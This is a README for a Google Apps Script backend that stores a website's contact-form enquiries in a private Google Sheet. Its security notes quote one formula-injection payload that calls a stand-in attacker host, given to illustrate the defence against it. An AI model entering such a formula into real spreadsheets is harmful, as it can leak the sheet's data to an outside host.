# Lead capture: website form → Google Apps Script → Google Sheets

This folder is the whole backend for the contact form. There is no server, no
third-party form service, no email provider and no paid infrastructure: the form
posts to a Google Apps Script web app that appends one row to a spreadsheet in
your own Google Drive.

```
contact.html  ──POST (text/plain JSON)──▶  Apps Script web app  ──▶  Sheet row
   assets/site.js                          Code.gs / doPost()      "Inquiries"
```

Nothing in this folder is deployed by Vercel. It is deployed once, by you, in
the Apps Script editor, and it lives in your own Google account.

| File | What it is |
|---|---|
| `Code.gs` | The web app: validation, sanitisation, dedupe, throttling, row insertion, `setup()` |
| `appsscript.json` | Manifest: V8 runtime, execute as the deploying account, anonymous web app |
| `README.md` | This document: setup, deployment, limits, security notes |

---

## 1. What the script does with a submission

1. Reads the request body. A JSON body sent as `text/plain` is normal; a plain
   HTML form post is also accepted, so the form still works if JavaScript dies.
2. Rejects a body that is not JSON, is not an object, or is larger than 20,000
   characters.
3. Discards a submission whose hidden bot field (`website`) is filled in. It
   answers "ok" so the bot learns nothing, but writes no row.
4. Sanitises every field: type, trim, collapse whitespace, cap length.
5. Validates on the server: name ≥ 2 characters, a real-looking business email,
   a service from the fixed list, at least 20 characters of description, a budget
   from the fixed list or blank. Client-side validation is treated as a
   convenience for the visitor, never as a guarantee.
6. Refuses a submission that claims to have been filled in faster than 1.5
   seconds.
7. Throttles: 4 submissions per email address per hour, 60 per hour overall.
8. Takes a script lock, so simultaneous submissions cannot interleave.
9. Checks for a duplicate (same name + email + description). A duplicate is
   reported back as already received, with the original reference, and is not
   written twice.
10. Appends exactly one row, with a UTC timestamp and a reference like
    `EBS-260822-7K2Q`, and answers
    `{"ok":true,"stored":true,"reference":"EBS-…","receivedAt":"…"}`. The
    timestamp is a real Date value, and `yyyy-mm-dd hh:mm:ss` is applied to that
    cell as the row is written, so every new row reads the same way regardless of
    the spreadsheet's locale. A formatting failure is logged and swallowed: the
    enquiry is already stored, so it must not be reported as an error.

Every failure answers `{"ok":false,"stored":false,"error":"<code>"}` where code
is one of `invalid_body`, `validation`, `too_fast`, `throttled`, `busy`,
`storage_failed`. The visitor sees a plain sentence, never an internal detail;
the detail goes to your execution log without any email address or description.

**Apps Script returns HTTP 200 even when it rejects a submission.** The website
therefore ignores the status line and reads `ok` and `stored` from the body. A
submission counts as delivered only when the body says `stored: true`.

## 2. The spreadsheet

**This exists already.** It was created through the authorized Google Sheets
connection, in the owner's account, and is fully formatted:

- Name: `Elite Bot Studios | Client Inquiries`
- ID: the long string between `/d/` and `/edit` in the spreadsheet's own URL.
  It is **deliberately not written in this repository**, because this repository
  is public. Open the file from Drive when you need it, or read it from the
  address bar.
- Owner: the Google account that deployed the web app

`setup()` therefore **adopts** it; it does not create a second one. See the
adoption rules at the top of `Code.gs`.

One worksheet, `Inquiries`, eleven columns:

| # | Column | Notes |
|---|---|---|
| A | Submission Date (UTC) | Real date value, formatted `yyyy-mm-dd hh:mm:ss` |
| B | Inquiry Reference | `EBS-YYMMDD-XXXX`, unambiguous alphabet (no 0/O/1/I) |
| C | Full Name | |
| D | Business Email | |
| E | Company Name | Optional |
| F | Service Required | The label, not the slug |
| G | Budget Range | The label, or blank |
| H | Project Description | Wrapped, up to 4,000 characters |
| I | Communication Consent | `implied-by-submission` — see §6 |
| J | Lead Status | Defaults to `New`; conditional formatting for New/Replied/Quoted/Won/Closed |
| K | Source Page | Path the form was submitted from |

The header row is frozen, a filter is attached, column widths are set, and every
column except the timestamp is forced to plain text (`@`). That last detail is
not cosmetic: it is half of the defence against formula injection (§5).

The file is private to your account. It is not published, not shared by link,
and no endpoint in the script can read it.

---

## 3. One-time setup — do this once, about fifteen minutes

You need a Google account. Use the account that should own the leads. Never send
your Google password or any OAuth token to anyone, including me; the steps below
never require it.

### Step 0 — the spreadsheet already exists

Do not create it again. You need two things from it: the ID above (for step 3)
and the URL (to look at the leads).

### Step 1 — create the Apps Script project

1. Go to <https://script.google.com/home> and sign in with the account that
   should own the sheet.
2. Click **New project**.
3. Click the project name ("Untitled project") at the top left and rename it
   `Elite Bot Studios — Lead Capture`.

This creates a standalone script bound to your account. Standalone is correct:
nothing about the website needs to be shared with Google.

### Step 2 — add the files

1. In the editor, delete the sample `function myFunction() {}` from `Code.gs`.
2. Open `apps-script/Code.gs` from this repository, copy all of it, and paste it
   into the editor's `Code.gs`.
3. Click **Save** (the disk icon).
4. Click the gear icon (**Project Settings**) in the left rail. Tick **Show
   "appsscript.json" manifest file in editor**. Go back to **Editor**, open
   `appsscript.json`, and replace its contents with this repository's
   `apps-script/appsscript.json`. Save.

The manifest is what makes the deployment behave: `executeAs: USER_DEPLOYING`
means the script runs as you, so visitors never see or need a Google account;
`access: ANYONE_ANONYMOUS` means the form can reach it without a login. Both are
needed for a public form and neither grants read access to the sheet.

### Step 3 — tell the script which spreadsheet to use, then run `setup()`

1. In the Apps Script editor, open **Project Settings** (the gear) and scroll to
   **Script Properties**.
2. **Add script property**: name `SPREADSHEET_ID`, value: the spreadsheet's own
   id — the part of its URL between `/d/` and `/edit`. Save.
3. In the editor's function dropdown choose **`setup`** and click **Run**.
4. Google asks for authorisation: **Review permissions** → choose the account →
   **Advanced** → **Go to Elite Bot Studios — Lead Capture (unsafe)**. The
   "(unsafe)" wording is routine for a personal script Google has not reviewed.
5. Approve the two scopes it lists: Sheets, and Drive access limited to files
   this app creates.

`setup()` then confirms it can open that spreadsheet, creates the `Inquiries`
worksheet only if the tab is somehow missing, re-applies the formatting (safe to
repeat), pins the time zone to UTC, and logs which spreadsheet it used and its
URL.

**It will not create a duplicate.** If `SPREADSHEET_ID` is absent and no file of
that name was created by the script, `setup()` stops with an error telling you to
set the property. Creating a second sheet silently is exactly the failure this
guard exists to prevent. (`ADOPT_SPREADSHEET_ID` and `ALLOW_CREATE_IF_MISSING` at
the top of `Code.gs` are the escape hatches; leave both alone unless you mean to
use them.)

### Step 4 — deploy as a web app

1. Click **Deploy → New deployment**.
2. Click the gear next to **Select type** and choose **Web app**.
3. Fill in:
   - **Description**: `Lead capture v1`
   - **Execute as**: **Me (your address)** — the script must write as you, the
     owner of the sheet. Choosing "User accessing the web app" would break the
     form, because visitors have no Google session.
   - **Who has access**: **Anyone** — this is required for a public contact form.
     It means anyone can *call* the endpoint; it does not mean anyone can read
     the sheet. The script's only anonymous action is appending a validated row.
4. Click **Deploy** and copy the **Web app URL**. It ends in `/exec`.

### Step 5 — point the website at it

1. Open `assets/site.js` in this repository.
2. Find the line near the contact-form section:
   ```js
   var LEAD_ENDPOINT = ''; /* paste the /exec deployment URL here */
   ```
3. Paste the `/exec` URL between the quotes. Nothing else changes.
4. Rebuild and re-check as usual: `python3 scripts/build_site.py`,
   `python3 scripts/build_sitemap.py`, `python3 scripts/audit_site.py`. Then
   deploy as normal.

While `LEAD_ENDPOINT` is empty the form transmits nothing at all and says so
plainly. It never fakes a success message.

**Status: done.** The constant holds the live deployment URL on
`integration/leads-google-sheets-2027`, verified end to end by a real submission
(one synthetic row, reference echoed back by the web app). The URL itself is not
repeated in this file: it is public, but there is no reason to keep a second copy
of it in the repository. `scripts/audit_site.py` fails the build if the constant
is ever blank again.

The web app URL is public. That is unavoidable and harmless: it grants write-only
access to one function, and the spreadsheet id, the sheet itself and the logs
stay private to your account. A secret pasted into a public JavaScript file
would not be a secret for one second, which is why nothing here depends on one.

### Step 6 — prove it end to end, once, with fake data

1. Open the deployed contact page.
2. Submit the form with obviously fake details:
   `Test Submission`, `test@example.com`, service *Not sure yet*, budget blank,
   description "Testing the enquiry form end to end, please ignore this row."
3. You should see **"Enquiry received — reference EBS-…"** with a reference.
4. Open the spreadsheet. There should be exactly one new row with that reference.
5. Submit the identical form again. You should see "We already have this
   enquiry", quoting the same reference, and the sheet must still have one row.
6. Set the row's **Lead Status** to `Closed`, then delete the row. That is the
   whole cleanup.

If step 3 fails: see §7.

### Step 7 — pushing a code change without breaking the website

The `/exec` URL belongs to a *deployment*, not to a version of the code. Editing
`Code.gs` and saving changes nothing for visitors until a new **version** is
attached to that same deployment. Do it this way and the URL the website already
holds keeps working:

1. Open the project at <https://script.google.com>, paste the new `Code.gs` over
   the old contents (Ctrl+A, then paste), and press **Save** (⌘S / Ctrl+S).
2. **Deploy → Manage deployments**.
3. Find the deployment whose URL ends in `/exec` — the one in `assets/site.js`.
   Click the **pencil** (Edit) on that row.
4. In **Version**, choose **New version** from the dropdown. Do not type a
   version number; the dropdown is the list.
5. Give it a description that matches the code, e.g. `v2026-08-22.2 — timestamp
   format on append`.
6. Leave **Execute as** and **Who has access** exactly as they are, and click
   **Deploy**. The `/exec` URL above the form does not change, and the website
   needs no edit and no redeploy.
7. Allow up to a minute for propagation, then check:
   ```
   curl -L <the /exec URL>
   ```
   The JSON `version` field is the proof. `VERSION` in `Code.gs` is bumped on
   every change for exactly this reason, so `2026-08-22.2` means the new code is
   live and `2026-08-22.1` means it is not yet.

**Do not use Deploy → New deployment** for an update. That creates a second
deployment with a *different* `/exec` URL, and the website would keep posting to
the old code. If a second deployment is ever created by mistake, delete it from
**Manage deployments** after confirming which URL the site uses.

Rolling back is the same screen: edit the deployment, pick the previous version
from the dropdown, deploy. Again, the URL stays put.

---

## 4. Limits you should know about

These are Google's, not the script's, and they are the honest ceiling on this
design:

| Limit | Free consumer account | What it means here |
|---|---|---|
| Script runtime per execution | 6 minutes | Irrelevant: one submission takes about a second |
| Simultaneous executions | 30 | The script lock serialises writes; the 31st caller waits or gets `busy` |
| Trigger/execution quota per day | ~20,000 executions (consumer) | One execution per form submission; far beyond a contact form |
| URL Fetch quota | 20,000 calls/day | Not used |
| Script cache | 6 hours max, not durable | Duplicate and throttle keys can vanish; the sheet scan backs dedupe up |
| Email quota | 100 recipients/day | Not used: this design sends no email |

Other honest limitations:

- **The script cannot see the visitor's IP address.** Apps Script does not
  expose it, so throttling is keyed on the submitted email plus a global
  ceiling. A determined attacker with many addresses is not stopped by
  throttling; it is stopped (or not) by Google's own abuse systems. Do not
  describe this as IP-based protection, because it is not.
- **The 60/hour global ceiling is a real ceiling.** A very good day for the site
  could, in theory, hit it. Raise `THROTTLE.globalPerHour` in `Code.gs` if that
  ever happens; the visitor gets a clear "busy, try again in a minute" message,
  and the email address next to the form, rather than a false success.
- **Duplicate detection is time-boxed.** It looks at the last 200 rows and a
  six-hour cache. A genuine resubmission a week later is recorded as a new
  enquiry, which is usually the right call.
- **No notification email.** By design — this branch uses no email provider. The
  sheet is the notification: open it, or turn on Google Sheets' own
  notification rules on the file (Tools → Notification settings) if you want a
  nudge. That is a per-file Drive setting, not part of this code.
- **Nothing here is a backup.** If the sheet is deleted from Drive it is gone.
  Drive's version history covers edits, not deletion.

## 5. Security notes

- **Execute as owner, anonymous access.** Visitors never authenticate; the
  script acts as you. It can therefore only do what it is written to do —
  append one row. There is no read method, and `doGet()` answers a health check
  containing a version string and nothing else.
- **Formula injection is handled.** A name, company or description beginning
  `=`, `+`, `-`, `@`, tab or carriage return is written with a leading
  apostrophe so Sheets treats it as text, and the columns are number-formatted
  as plain text as a second layer. A value like
  `=IMPORTXML("http://attacker/","//x")` is stored as that string and never
  executes.
- **Every field is validated server-side**, with length caps: name 120,
  email 254, company 160, service and budget from fixed lists, description
  4,000, page 200. No client value is trusted.
- **Nothing sensitive is logged.** Failures log an error message and, if one had
  been issued, the reference. Never the email address, never the description.
- **Error messages are generic to the visitor** and specific only in your log.
- **The spreadsheet id lives in Script Properties**, not in the website, not in
  this repository, and not in the manifest.
- **The honeypot and the timing check are cheap, not clever.** They stop naive
  bots. They are not a substitute for Google's own abuse handling.
- **A secret in public JavaScript is not a security measure.** The endpoint URL
  is public and is treated as public. Everything that must stay private stays in
  your Google account.

If your Google Workspace policy forbids "Anyone" web-app access, do not weaken
the deployment to work around it. Two safe options: deploy with access
**Anyone within your organisation** and place the form behind the same
restriction (it will then only work for signed-in users of your domain, which is
useless for a public form), or keep anonymous access and instead reduce exposure
by adding a Cloudflare Turnstile check to the form. Ask before changing either:
the second option changes the form's appearance, which the current brief
forbids.

## 6. Consent, retention and deletion

The form has **no consent checkbox**, and the brief requires the form to stay
visually unchanged. So consent is recorded as `implied-by-submission`: the visitor
submits a business enquiry voluntarily, the privacy notice states what is stored,
where, why and for how long, and the privacy notice is linked from the form page.
If a checkbox is ever added, change `CONSENT_VALUE` at the top of `Code.gs` and
the privacy notice together.

Retention: enquiries are kept while the conversation is live and, for clients,
for the project; stale enquiries are cleared annually. Deletion is deleting the
row. Nothing else holds the data — there is no database, no CRM and no mailing
list.

## 7. When something goes wrong

| Symptom on the site | Likely cause | Fix |
|---|---|---|
| "not connected on this deployment" | `LEAD_ENDPOINT` is empty | Step 5 |
| "That did not send", log says `spreadsheet_not_configured` | `setup()` has not run, or the property was deleted | Re-run `setup()` |
| Log says `worksheet_missing` | Someone renamed the `Inquiries` tab | Rename it back, or set `SHEET_NAME` in `Code.gs` |
| `setup()` says "No spreadsheet found" | The `SPREADSHEET_ID` script property is missing | Add it (step 3) — do not let it create a second sheet |
| Column A shows `12/12/2026 13:23:50` instead of the ISO pattern | The deployment is running an older version, from before the row was formatted on write | Push a new version (step 6) |
| Log says `You do not have permission…` | The deploying account cannot open the sheet (wrong account, or the sheet was moved to another account's Drive) | Re-run `setup()` while signed in as the owner |
| Every submission says "briefly busy" | Lock contention, or the global ceiling was hit | Check the log; raise `THROTTLE.globalPerHour` if it is genuine traffic |
| Browser console shows a CORS error | The deployment is not "Anyone", or the URL is not the `/exec` one | Redeploy with the right access setting, re-copy the URL |
| Nothing in the sheet but the site said "received" | Should be impossible: the site requires `stored:true` | Check the deployment URL points at *this* script's version |

To change the code later: **Deploy → Manage deployments → edit (pencil) → Version:
New version → Deploy**. Editing the file alone changes nothing; a new version is
what goes live.

To revoke everything: **Deploy → Manage deployments → Archive**, then delete the
spreadsheet from Drive if the data should go too.
